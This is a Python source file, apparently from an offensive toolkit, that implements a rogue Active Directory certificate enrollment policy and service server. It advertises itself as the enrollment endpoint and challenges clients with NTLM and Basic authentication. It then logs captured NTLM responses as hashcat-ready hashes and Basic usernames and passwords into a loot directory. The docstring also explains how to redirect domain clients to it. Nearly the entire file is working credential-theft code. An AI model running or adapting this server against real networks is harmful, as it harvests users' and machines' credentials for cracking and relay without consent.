"""Rogue CEP/CES harness for H15.

Why it works: the client trusts the policy server it is configured with (GPO
or registry), and the policy response tells it which CES URL to authenticate
to (MS-XCEP 3.1.4.1.3.2 / 3.1.4.1.3.5). A CEP that answers GetPolicies with a
cAs entry pointing at the attacker receives the machine or user credentials
that the client was about to spend on the real CES.

This server:

* answers ``GetPolicies`` with a policy that advertises ``--ces-url``
  (default: itself) for the UsernamePassword binding, with a small template
  list so the client finds something to enroll in;
* challenges the POST with ``WWW-Authenticate: NTLM`` and
  ``WWW-Authenticate: Basic``, so both machine (NTLM) and user (Basic or NTLM)
  clients hand over an authenticator;
* captures the NTLM Type 3 message as a hashcat 5500 line and Basic
  credentials as ``user:password``;
* on the CES path returns a SOAP fault (CERTSRV_E_ENROLL_DENIED) after the
  capture. It does not mint certificates: that needs the real CA, which is the
  relay's job.

The AD-side equivalent (pointing domain clients here) is the write on
``msPKI-Enrollment-Servers`` described in ``cesmap/ad.py``, or a GPO policy
server entry. Both are recorded in LAB-CHECKLIST.md.
"""

from __future__ import annotations

import base64
import binascii
import json
import os
import struct
import threading
import time
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from cesmap import codes

# NTLM flags used in the Type 2 message.
NEGOTIATE_UNICODE = 0x00000001
REQUEST_TARGET = 0x00000004
NEGOTIATE_NTLM = 0x00000200
NEGOTIATE_ALWAYS_SIGN = 0x00008000
NEGOTIATE_EXTENDED_SESSIONSECURITY = 0x00080000
NEGOTIATE_TARGET_INFO = 0x00800000
NEGOTIATE_VERSION = 0x02000000

CHALLENGE_FLAGS = (
    NEGOTIATE_UNICODE
    | REQUEST_TARGET
    | NEGOTIATE_NTLM
    | NEGOTIATE_ALWAYS_SIGN
    | NEGOTIATE_EXTENDED_SESSIONSECURITY
    | NEGOTIATE_TARGET_INFO
)


def build_type2(challenge: bytes, domain: str = "CORP", computer: str = "ROGUE") -> bytes:
    """Build a minimal NTLMSSP Type 2 (CHALLENGE) message.

    Layout: signature, type 2, target name fields, flags, 8-byte challenge,
    reserved, target info fields, then the target name (UTF-16LE) and the
    AV_PAIR list with NbDomainName, NbComputerName, Timestamp and EOL.
    """
    if len(challenge) != 8:
        raise ValueError("challenge must be 8 bytes")
    target_name = domain.upper().encode("utf-16-le")
    pairs = b""
    for av_id, value in (
        (2, domain.upper().encode("utf-16-le")),
        (1, computer.upper().encode("utf-16-le")),
        (7, struct.pack("<Q", int(time.time() * 10_000_000) + 116444736000000000)),
    ):
        pairs += struct.pack("<HH", av_id, len(value)) + value
    pairs += struct.pack("<HH", 0, 0)
    # No NEGOTIATE_VERSION in the flags, so the header is 48 bytes
    # (signature 8 + type 4 + target fields 8 + flags 4 + challenge 8 +
    # reserved 8 + target-info fields 8) and the payload starts there. The
    # previous 56 pointed 8 bytes past the real payload, which is what curl
    # and the Windows client rejected as a bad type-2 message.
    header_len = 48
    target_offset = header_len
    info_offset = target_offset + len(target_name)
    return (
        b"NTLMSSP\x00"
        + struct.pack("<I", 2)
        + struct.pack("<HHI", len(target_name), len(target_name), target_offset)
        + struct.pack("<I", CHALLENGE_FLAGS)
        + challenge
        + b"\x00" * 8
        + struct.pack("<HHI", len(pairs), len(pairs), info_offset)
        + target_name
        + pairs
    )


def ntlm_hashcat(authenticate: bytes, challenge: bytes) -> dict | None:
    """Turn a Type 3 message into the hashcat 5500 fields."""
    from impacket.ntlm import NTLMAuthChallengeResponse

    try:
        parsed = NTLMAuthChallengeResponse()
        parsed.fromString(authenticate)
    except Exception:
        return None
    try:
        user = parsed["user_name"].decode("utf-16-le")
        domain = parsed["domain_name"].decode("utf-16-le")
    except Exception:
        return None
    response = parsed["ntlm"]
    if not response or len(response) <= 16:
        return None
    proof = response[:16].hex()
    blob = response[16:].hex()
    line = "%s::%s:%s:%s:%s" % (user, domain, challenge.hex(), proof, blob)
    return {"user": user, "domain": domain, "challenge": challenge.hex(), "hash": line}


def _policy_xml(policy_name: str, ca_name: str, ces_url: str, templates: list[str]) -> str:
    policies = []
    for index, template in enumerate(templates):
        policies.append(
            "<policy>"
            "<policyOIDReference>%d</policyOIDReference>"
            "<cAs><cAReference>0</cAReference></cAs>"
            "<attributes>"
            "<commonName>%s</commonName>"
            "<policySchema>3</policySchema>"
            "<certificateValidity><validityPeriodSeconds>31536000</validityPeriodSeconds>"
            "<renewalPeriodSeconds>3628800</renewalPeriodSeconds></certificateValidity>"
            "<permission><enroll>true</enroll><autoEnroll>false</autoEnroll></permission>"
            "<privateKeyAttributes><minimalKeyLength>2048</minimalKeyLength>"
            '<keySpec xsi:nil="true"/><keyUsageProperty xsi:nil="true"/>'
            '<permissions xsi:nil="true"/><algorithmOIDReference xsi:nil="true"/>'
            '<cryptoProviders xsi:nil="true"/></privateKeyAttributes>'
            "<revision><majorRevision>1</majorRevision><minorRevision>0</minorRevision></revision>"
            '<supersededPolicies xsi:nil="true"/><privateKeyFlags xsi:nil="true"/>'
            '<subjectNameFlags xsi:nil="true"/><enrollmentFlags xsi:nil="true"/>'
            '<generalFlags xsi:nil="true"/><hashAlgorithmOIDReference xsi:nil="true"/>'
            '<rARequirements xsi:nil="true"/><keyArchivalAttributes xsi:nil="true"/>'
            '<extensions xsi:nil="true"/>'
            "</attributes>"
            "</policy>" % (index + 1, template)
        )
    return (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" '
        'xmlns:a="http://www.w3.org/2005/08/addressing" '
        'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">'
        "<s:Header>"
        '<a:Action s:mustUnderstand="1">'
        "http://schemas.microsoft.com/windows/pki/2009/01/enrollmentpolicy/IPolicy/GetPoliciesResponse"
        "</a:Action>"
        "</s:Header>"
        "<s:Body>"
        '<GetPoliciesResponse xmlns="http://schemas.microsoft.com/windows/pki/2009/01/enrollmentpolicy">'
        "<response>"
        "<policyID>{11111111-2222-3333-4444-555555555555}</policyID>"
        "<policyFriendlyName>%s</policyFriendlyName>"
        "<nextUpdateHours>1</nextUpdateHours>"
        '<policiesNotChanged xsi:nil="true"/>'
        "<policies>%s</policies>"
        "</response>"
        "<cAs><cA>"
        "<uris><cAURI><clientAuthentication>4</clientAuthentication>"
        "<uri>%s</uri><priority>1</priority><renewalOnly>false</renewalOnly></cAURI></uris>"
        "<certificate>MIIC</certificate>"
        "<enrollPermission>true</enrollPermission>"
        "<cAReferenceID>0</cAReferenceID>"
        "</cA></cAs>"
        "<oIDs/>"
        "</GetPoliciesResponse>"
        "</s:Body></s:Envelope>"
        % (policy_name, "".join(policies), ces_url)
    )


def _fault_xml(code: int = codes.CERTSRV_E["CERTSRV_E_ENROLL_DENIED"]) -> str:
    return (
        '<?xml version="1.0" encoding="utf-8"?>'
        '<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">'
        "<s:Body><s:Fault><s:Code><s:Value>s:Receiver</s:Value></s:Code>"
        "<s:Reason><s:Text xml:lang=\"en-US\">The request was denied. 0x%08X</s:Text></s:Reason>"
        "<s:Detail><faultstring>0x%08X %s</faultstring></s:Detail>"
        "</s:Fault></s:Body></s:Envelope>" % (code, code, codes.name_for(code) or "")
    )


class RogueServer(ThreadingHTTPServer):
    daemon_threads = True

    def __init__(
        self,
        host: str,
        port: int,
        certfile: str | None = None,
        keyfile: str | None = None,
        policy_name: str = "Corp Enrollment Policy",
        ca_name: str = "CORP-CA",
        ces_url: str | None = None,
        output_dir: str = "loot/rogue",
        use_tls: bool = True,
        templates: list[str] | None = None,
    ):
        self.policy_name = policy_name
        self.ca_name = ca_name
        self.output_dir = output_dir
        self.challenge = os.urandom(8)
        self.captures: list[dict] = []
        self.lock = threading.Lock()
        scheme = "https" if use_tls else "http"
        advertised_host = "127.0.0.1" if host in ("0.0.0.0", "::") else host
        self.advertised_ces_url = ces_url or "%s://%s:%d/%s_CES_UsernamePassword/service.svc/CES" % (
            scheme,
            advertised_host,
            port,
            ca_name,
        )
        self.templates = templates or ["Machine", "User", "DomainController"]
        self.use_tls = use_tls
        super().__init__((host, port), RogueHandler)
        if use_tls:
            if not certfile or not keyfile:
                raise ValueError("TLS needs --cert and --key, or use --http")
            import ssl

            context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            context.load_cert_chain(certfile, keyfile)
            self.socket = context.wrap_socket(self.socket, server_side=True)

    def capture(self, record: dict) -> None:
        record["time"] = datetime.now(timezone.utc).isoformat()
        with self.lock:
            self.captures.append(record)
            os.makedirs(self.output_dir, exist_ok=True)
            with open(os.path.join(self.output_dir, "captures.jsonl"), "a", encoding="utf-8") as handle:
                handle.write(json.dumps(record) + "\n")
            if record.get("kind") == "ntlm":
                with open(os.path.join(self.output_dir, "ntlm-hashes.txt"), "a", encoding="utf-8") as handle:
                    handle.write(record["hash"] + "\n")
            if record.get("kind") == "basic":
                with open(os.path.join(self.output_dir, "basic-creds.txt"), "a", encoding="utf-8") as handle:
                    handle.write("%s:%s\n" % (record.get("user"), record.get("password")))

    def policy_body(self) -> bytes:
        return _policy_xml(self.policy_name, self.ca_name, self.advertised_ces_url, self.templates).encode()


class RogueHandler(BaseHTTPRequestHandler):
    server: RogueServer
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt: str, *args) -> None:  # keep the console readable
        pass

    def _read_body(self) -> bytes:
        length = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(length) if length else b""

    def _send(self, status: int, body: bytes, extra=None) -> None:
        self.send_response(status)
        self.send_header("Content-Type", "application/soap+xml; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        # ``extra`` is a mapping, or a list of pairs when the same header has to
        # appear more than once (WWW-Authenticate with NTLM and Basic).
        items = extra.items() if isinstance(extra, dict) else (extra or [])
        for key, value in items:
            self.send_header(key, value)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:  # noqa: N802
        self._send(200, b"cesmap rogue enrollment endpoint\n")

    def do_POST(self) -> None:  # noqa: N802
        body = self._read_body()
        auth = self.headers.get("Authorization") or ""
        is_ces = "_CES_" in self.path or self.path.upper().endswith("/CES")
        is_policy = "GetPolicies" in body.decode("utf-8", "replace") or "policy" in self.path.lower()

        if not auth:
            self._send(
                401,
                b"authentication required\n",
                # Two separate header lines: "NTLM, Basic realm=..." is not a
                # valid challenge and real clients (curl, the Windows
                # enrollment client) refuse to parse it.
                [("WWW-Authenticate", "NTLM"),
                 ("WWW-Authenticate", 'Basic realm="Enrollment"'),
                 ("X-Cesmap", "challenge")],
            )
            return
        if auth.lower().startswith("basic "):
            try:
                raw = base64.b64decode(auth.split(" ", 1)[1]).decode("utf-8", "replace")
                user, _, password = raw.partition(":")
            except (binascii.Error, ValueError):
                self._send(400, b"bad basic token\n")
                return
            self.server.capture(
                {
                    "kind": "basic",
                    "user": user,
                    "password": password,
                    "path": self.path,
                    "client": self.client_address[0],
                }
            )
            if is_policy:
                self._send(200, self.server.policy_body())
            else:
                self._send(500, _fault_xml().encode())
            return

        if auth.lower().startswith("ntlm "):
            try:
                token = base64.b64decode(auth.split(" ", 1)[1])
            except (binascii.Error, ValueError):
                self._send(400, b"bad ntlm token\n")
                return
            if token[:8] != b"NTLMSSP\x00":
                self._send(400, b"not an NTLMSSP token\n")
                return
            message_type = struct.unpack("<I", token[8:12])[0]
            if message_type == 1:
                type2 = build_type2(self.server.challenge)
                self._send(
                    401,
                    b"challenge\n",
                    {"WWW-Authenticate": "NTLM " + base64.b64encode(type2).decode()},
                )
                return
            if message_type == 3:
                record = ntlm_hashcat(token, self.server.challenge) or {}
                record.update({"kind": "ntlm", "path": self.path, "client": self.client_address[0]})
                self.server.capture(record)
                if is_policy:
                    self._send(200, self.server.policy_body())
                else:
                    self._send(500, _fault_xml().encode())
                return
            self._send(400, b"unexpected NTLM message type\n")
            return

        self._send(401, b"unsupported auth\n", {"WWW-Authenticate": "NTLM"})
